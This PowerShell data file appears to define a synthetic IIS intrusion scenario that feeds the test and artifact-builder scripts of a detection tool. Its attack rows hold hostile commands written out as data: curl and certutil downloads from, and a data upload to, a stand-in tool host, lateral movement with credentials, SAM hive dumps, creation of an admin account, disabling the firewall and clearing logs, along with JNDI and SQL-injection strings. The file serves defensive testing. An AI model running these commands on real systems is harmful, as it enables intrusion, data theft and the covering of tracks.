# Full chain scenario: three attackers, lateral movement, exfiltration.
# Every name, address and command here is invented. All IP addresses are
# documentation addresses. Nothing in this file is ever started: the commands
# are text that the artifact builder writes into made-up evidence.
#
# Times are HH:mm:ss (or HH:mm:ss.fff) on 2026-11-20 UTC, unless they carry a date.
# Read by tests/Build-LabArtifacts.ps1 and tests/Test-NemesIIS_Hunter.ps1.
@{
    Name = 'Full chain: three attackers, lateral movement, exfiltration'

    Hosts = @{
        WEB01  = '10.0.0.5'
        FILE01 = '10.0.0.6'
        WS01   = '10.0.0.7'
    }

    Attackers = @{
        A = '203.0.113.10'
        B = '203.0.113.11'
        C = '203.0.113.12'
    }

    Others = @{
        Scanner       = '198.51.100.50'
        ToolHost      = '198.51.100.99'
        BenignClients = @('192.0.2.10', '192.0.2.11')
    }

    # The page path after the attack id, the same as $tail in tests/Lib/NemesIIS-Helpers.ps1.
    Tail = '/.../.../.../.../.../.../.../.../Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx'

    Benign = @{
        From        = '09:30:00'
        To          = '09:59:00'
        StepSeconds = 60
        UserAgent   = 'Mozilla/5.0'
        Requests    = @(
            @{ Method = 'GET'; Path = '/'; Status = 200 }
            @{ Method = 'GET'; Path = '/Default.aspx'; Status = 200 }
            @{ Method = 'GET'; Path = '/favicon.ico'; Status = 200 }
            @{ Method = 'POST'; Path = '/login'; Status = 302 }
        )
    }

    OtherAttacks = @(
        @{ Time = '09:45:00'; Method = 'GET'; Path = '/products.aspx?id=1%27+OR+1%3D1--'; Status = 500; IP = '198.51.100.50'; UserAgent = 'python' }
        @{ Time = '09:46:00'; Method = 'GET'; Path = '/'; Status = 200; IP = '198.51.100.50'; UserAgent = '${jndi:ldap://198.51.100.99/x}' }
        @{ Time = '09:47:00'; Method = 'GET'; Path = '/admin'; Status = 404; IP = '198.51.100.50'; UserAgent = 'sqlmap/1.5' }
    )

    Refused = @{ Time = '10:00:53'; Attacker = 'C'; Path = '/(X(A))/x%E2%80%A8.aspx'; Status = 400; Reason = 'URL' }

    # One request with the same ID and status 200 is written for each row, at the row time.
    Compiled = @(
        @{ ID = 'aaaa0001'; Time = '10:00:00'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c whoami > C:\Windows\Temp\oaaaa1.txt' }
        @{ ID = 'aaaa0002'; Time = '10:00:03'; Attacker = 'A'; Code = 'R'; OutputFile = 'oaaaa1.txt' }
        @{ ID = 'aaaa0003'; Time = '10:00:10'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c curl -f -o C:\Windows\Temp\upd.exe http://198.51.100.99/u' }
        @{ ID = 'aaaa0004'; Time = '10:00:15'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c C:\Windows\Temp\upd.exe --mode discovery' }
        @{ ID = 'aaaa0005'; Time = '10:00:25'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c net use \\FILE01\C$ /user:CORP\svc_backup P@ssw0rd_LAB & copy C:\Windows\Temp\upd.exe \\FILE01\C$\Windows\Temp\upd.exe & sc \\FILE01 create UpdSvc binPath= C:\Windows\Temp\upd.exe & sc \\FILE01 start UpdSvc' }
        @{ ID = 'aaaa0006'; Time = '10:00:40'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c robocopy \\FILE01\C$\Shares\Finance C:\Windows\Temp\staging /E /B & powershell -NoP -C "Compress-Archive C:\Windows\Temp\staging C:\Windows\Temp\Finance.zip"' }
        @{ ID = 'aaaa0007'; Time = '10:00:55'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c curl -T C:\Windows\Temp\Finance.zip http://198.51.100.99/up' }
        @{ ID = 'aaaa0008'; Time = '10:01:05'; Attacker = 'A'; Code = 'C'; Command = 'certutil -urlcache -f http://198.51.100.99/u C:\Windows\Temp\c.dat' }
        @{ ID = 'aaaa0010'; Time = '10:02:00'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c net user svc_help P@ssw0rd_LAB2 /add & net localgroup Administrators svc_help /add' }
        @{ ID = 'aaaa0011'; Time = '10:02:10'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c copy C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\machine.config C:\Lab\stage\ & copy C:\inetpub\wwwroot\web.config C:\Lab\stage\ & reg save HKLM\SAM C:\Lab\stage\SAM.hiv & reg save HKLM\SYSTEM C:\Lab\stage\SYSTEM.hiv' }
        @{ ID = 'aaaa0012'; Time = '10:02:20'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c bitsadmin /create job1 & bitsadmin /addfile job1 C:\Lab\payload.bin C:\Windows\Temp\bits.exe & bitsadmin /resume job1' }
        @{ ID = 'aaaa0013'; Time = '10:02:30'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c echo <%@ Page Language="C#" %><% Response.Write("NEMESIIS-WS-" + Server.HtmlEncode(Request["t"])); %> > C:\inetpub\wwwroot\updates.aspx & curl http://10.0.0.5/updates.aspx?t=1' }
        # Fileless step: the base64 is the source of a harmless C# class that is
        # compiled inside w3wp and held only in memory (lab-safe mock, not a
        # backdoor). It plants no file, so there is no $MFT row by design.
        @{ ID = 'aaaa0015'; Time = '10:02:35'; Attacker = 'A'; Code = 'C'; Payload = 'cHVibGljIHN0YXRpYyBjbGFzcyBOZW1lc0xhYk1lbW9yeVNoZWxsIHsKICAgIHB1YmxpYyBzdGF0aWMgcmVhZG9ubHkgc3RyaW5nIE1hcmtlciA9ICJORU1FU0lJUy1NRU1TSEVMTC1MQUItMjAyNi0xMTE1IjsKfQ=='; Command = 'powershell -NoP -C $s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("cHVibGljIHN0YXRpYyBjbGFzcyBOZW1lc0xhYk1lbW9yeVNoZWxsIHsKICAgIHB1YmxpYyBzdGF0aWMgcmVhZG9ubHkgc3RyaW5nIE1hcmtlciA9ICJORU1FU0lJUy1NRU1TSEVMTC1MQUItMjAyNi0xMTE1IjsKfQ==")); Add-Type -TypeDefinition $s # NEMESIIS-MEMSHELL-LAB-2026-1115 in w3wp memory' }
        @{ ID = 'aaaa0014'; Time = '10:02:45'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c netsh advfirewall set allprofiles state off' }
        @{ ID = 'aaaa0009'; Time = '10:03:10'; Attacker = 'A'; Code = 'C'; Command = 'cmd /c del C:\Windows\Temp\upd.exe & del C:\Windows\Temp\Finance.zip & wevtutil cl System' }
        @{ ID = 'bbbb0001'; Time = '10:10:00'; Attacker = 'B'; Code = 'C'; Command = 'cmd /c whoami > C:\Windows\Temp\obbbb1.txt' }
        @{ ID = 'bbbb0002'; Time = '10:10:03'; Attacker = 'B'; Code = 'R'; OutputFile = 'obbbb1.txt' }
        @{ ID = 'bbbb0003'; Time = '10:10:10'; Attacker = 'B'; Code = 'C'; Command = 'cmd /c schtasks /create /tn EdgeUpdate /tr "cmd /c whoami > C:\Windows\Temp\b.txt" /sc minute /mo 30 /ru SYSTEM & schtasks /run /tn EdgeUpdate' }
        @{ ID = 'bbbb0004'; Time = '10:10:40'; Attacker = 'B'; Code = 'R'; OutputFile = 'b.txt' }
    )

    RequestsNoFile = @(
        @{ ID = 'cccc0001'; Time = '10:00:50'; Attacker = 'C'; Status = 404 }
        @{ ID = 'cccc0002'; Time = '10:00:51'; Attacker = 'C'; Status = 404 }
        @{ ID = 'cccc0003'; Time = '10:00:52'; Attacker = 'C'; Status = 500 }
    )

    # Extra host events. The builder adds one Sysmon 1 and one 4688 event for
    # every Compiled row by itself (0.4 s and 0.5 s after the request).
    Events = @(
        @{ Kind = 'Network'; Time = '10:00:10.400'; Computer = 'WEB01'; Image = 'C:\Windows\System32\curl.exe'; DestinationIp = '198.51.100.99'; DestinationPort = 80; Protocol = 'tcp'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'FileCreate'; Time = '10:00:10.600'; Computer = 'WEB01'; Image = 'C:\Windows\System32\curl.exe'; TargetFilename = 'C:\Windows\Temp\upd.exe'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'Process'; Time = '10:00:15.600'; Computer = 'WEB01'; PID = 2001; Image = 'C:\Windows\System32\net.exe'; CommandLine = 'net  group "Domain Admins" /domain'; User = 'NT AUTHORITY\SYSTEM'; ParentRow = 'aaaa0004' }
        @{ Kind = 'Process'; Time = '10:00:15.700'; Computer = 'WEB01'; PID = 2002; Image = 'C:\Windows\System32\net1.exe'; CommandLine = 'net1  group "Domain Admins" /domain'; User = 'NT AUTHORITY\SYSTEM'; PPID = 2001; ParentImage = 'C:\Windows\System32\net.exe'; ParentCommandLine = 'net  group "Domain Admins" /domain'; ParentUser = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'Process'; Time = '10:00:15.800'; Computer = 'WEB01'; PID = 2003; Image = 'C:\Windows\System32\nltest.exe'; CommandLine = 'nltest /dclist:'; User = 'NT AUTHORITY\SYSTEM'; ParentRow = 'aaaa0004' }
        @{ Kind = 'Logon'; Time = '10:00:26.000'; Computer = 'FILE01'; LogonType = 3; TargetUser = 'CORP\svc_backup'; IpAddress = '10.0.0.5'; WorkstationName = 'WEB01' }
        @{ Kind = 'Service'; Time = '10:00:26.500'; Computer = 'FILE01'; ServiceName = 'UpdSvc'; ImagePath = 'C:\Windows\Temp\upd.exe'; ServiceType = 'user mode service'; StartType = 'demand start'; AccountName = 'LocalSystem' }
        @{ Kind = 'Process'; Time = '10:00:27.000'; Computer = 'FILE01'; PID = 3001; Image = 'C:\Windows\Temp\upd.exe'; CommandLine = 'C:\Windows\Temp\upd.exe'; User = 'NT AUTHORITY\SYSTEM'; PPID = 600; ParentImage = 'C:\Windows\System32\services.exe'; ParentCommandLine = 'C:\Windows\system32\services.exe'; ParentUser = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'FileCreate'; Time = '10:00:41.000'; Computer = 'WEB01'; Image = 'C:\Windows\System32\cmd.exe'; TargetFilename = 'C:\Windows\Temp\Finance.zip'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'Network'; Time = '10:00:55.400'; Computer = 'WEB01'; Image = 'C:\Windows\System32\curl.exe'; DestinationIp = '198.51.100.99'; DestinationPort = 80; Protocol = 'tcp'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'LogClear'; Time = '10:03:11.000'; Computer = 'WEB01'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'UserCreated'; Time = '10:02:01.000'; Computer = 'WEB01'; TargetUser = 'svc_help' }
        @{ Kind = 'PasswordSet'; Time = '10:02:02.000'; Computer = 'WEB01'; TargetUser = 'svc_help' }
        @{ Kind = 'GroupMember'; Time = '10:02:03.000'; Computer = 'WEB01'; Group = 'Administrators'; Member = 'CORP\svc_help' }
        @{ Kind = 'Bits'; Time = '10:02:21.000'; Computer = 'WEB01'; JobTitle = 'job1'; JobId = '{11111111-2222-3333-4444-555555555555}'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'FileCreate'; Time = '10:02:31.000'; Computer = 'WEB01'; Image = 'C:\Windows\System32\cmd.exe'; TargetFilename = 'C:\inetpub\wwwroot\updates.aspx'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'Registry'; Time = '10:02:46.000'; Computer = 'WEB01'; Image = 'C:\Windows\System32\netsh.exe'; TargetObject = 'HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\StandardProfile\EnableFirewall'; Details = 'DWORD (0x00000000)'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'Registry'; Time = '10:02:46.100'; Computer = 'WEB01'; Image = 'C:\Windows\System32\netsh.exe'; TargetObject = 'HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\DomainProfile\EnableFirewall'; Details = 'DWORD (0x00000000)'; User = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'Process'; Time = '10:10:11.000'; Computer = 'WEB01'; PID = 4001; Image = 'C:\Windows\System32\cmd.exe'; CommandLine = 'cmd.exe /c whoami > C:\Windows\Temp\b.txt'; User = 'NT AUTHORITY\SYSTEM'; PPID = 610; ParentImage = 'C:\Windows\System32\svchost.exe'; ParentCommandLine = 'C:\Windows\system32\svchost.exe -k netsvcs'; ParentUser = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'Process'; Time = '10:00:58.000'; Computer = 'WEB01'; PID = 5001; Image = 'C:\Windows\System32\rundll32.exe'; CommandLine = 'rundll32.exe -s ClientLibrary'; User = 'NT AUTHORITY\SYSTEM'; PPID = 611; ParentImage = 'C:\Windows\System32\svchost.exe'; ParentCommandLine = 'C:\Windows\system32\svchost.exe -k netsvcs'; ParentUser = 'NT AUTHORITY\SYSTEM' }
        @{ Kind = 'Process'; Time = '10:05:00.000'; Computer = 'WEB01'; PID = 5002; Image = 'C:\Windows\System32\notepad.exe'; CommandLine = 'notepad.exe'; User = 'CORP\operator'; PPID = 612; ParentImage = 'C:\Windows\explorer.exe'; ParentCommandLine = 'explorer.exe'; ParentUser = 'CORP\operator' }
        @{ Kind = 'Process'; Time = '10:11:05.000'; Computer = 'WEB01'; PID = 5003; Image = 'C:\Windows\System32\certutil.exe'; CommandLine = 'certutil -urlcache -f http://198.51.100.99/x C:\Windows\Temp\c.dat'; User = 'CORP\operator'; PPID = 612; ParentImage = 'C:\Windows\explorer.exe'; ParentCommandLine = 'explorer.exe'; ParentUser = 'CORP\operator' }
    )

    # $J and $MFT entries. Action is New or Delete. A path without a date is on the lab day.
    Files = @(
        @{ Path = 'C:\Windows\Temp\oaaaa1.txt'; Time = '10:00:02'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\upd.exe'; Time = '10:00:11'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\staging\a.txt'; Time = '10:00:41'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\staging\b.txt'; Time = '10:00:41'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\staging\c.txt'; Time = '10:00:41'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\Finance.zip'; Time = '10:00:42'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\c.dat'; Time = '10:01:06'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\obbbb1.txt'; Time = '10:10:05'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\b.txt'; Time = '10:10:11'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\upd.exe'; Time = '10:03:11'; Action = 'Delete' }
        @{ Path = 'C:\Windows\Temp\Finance.zip'; Time = '10:03:11'; Action = 'Delete' }
        @{ Path = 'C:\Lab\stage\machine.config'; Time = '10:02:11'; Action = 'New' }
        @{ Path = 'C:\Lab\stage\SAM.hiv'; Time = '10:02:12'; Action = 'New' }
        @{ Path = 'C:\Lab\stage\SYSTEM.hiv'; Time = '10:02:13'; Action = 'New' }
        @{ Path = 'C:\Windows\Temp\bits.exe'; Time = '10:02:22'; Action = 'New' }
        @{ Path = 'C:\inetpub\wwwroot\updates.aspx'; Time = '10:02:31'; Action = 'New' }
        @{ Path = 'C:\Windows\Old\upd.exe'; Time = '2024-05-01 10:00:00'; Action = 'New' }
        @{ Path = 'C:\Windows\Old\upd.exe'; Time = '2024-05-02 10:00:00'; Action = 'Delete' }
    )

    # A week of older IIS logs, for the noise and the "before the attack" counts.
    OldLogs = @{
        Days                = 7
        From                = '2026-11-14'
        BenignPerDay        = 200
        MaxAttackLinesPerDay = 300
        RotatedDay          = '2026-11-13'
    }

    Amcache = @(
        @{ Path = 'c:\windows\temp\upd.exe'; SHA1 = '0000000000000000000000000000000000000001'; Time = '10:00:11' }
    )

    # Hayabusa results. Match names the event they fired on.
    Alerts = @(
        @{ Time = '10:10:11'; Level = 'Medium'; RuleTitle = 'Web Shell Create Scheduled Task'; Computer = 'WEB01'; Channel = 'Microsoft-Windows-Sysmon/Operational'; EventID = 1; Match = 'schtasks /create'; MitreTags = @('T1053.005') }
        @{ Time = '10:03:11'; Level = 'Low'; RuleTitle = 'Generic Log Clear'; Computer = 'WEB01'; Channel = 'System'; EventID = 104; Match = 'wevtutil cl System'; MitreTags = @('T1070.001') }
    )

    Truth = @{
        A = @{ Result = 'Commands ran as SYSTEM'; Requests = 15 }
        B = @{ Result = 'Commands ran'; Requests = 4 }
        C = @{ Result = 'Tried only'; Requests = 3 }
        NotListed = @('198.51.100.50', '198.51.100.99', '192.0.2.10', '192.0.2.11')
        TaskRunCommand = 'cmd.exe /c whoami > C:\Windows\Temp\b.txt'
        HostComputer = 'FILE01'
        GraphLanes = @('ip', 'web', 'compiled', 'cmd', 'file', 'alert')
    }
}
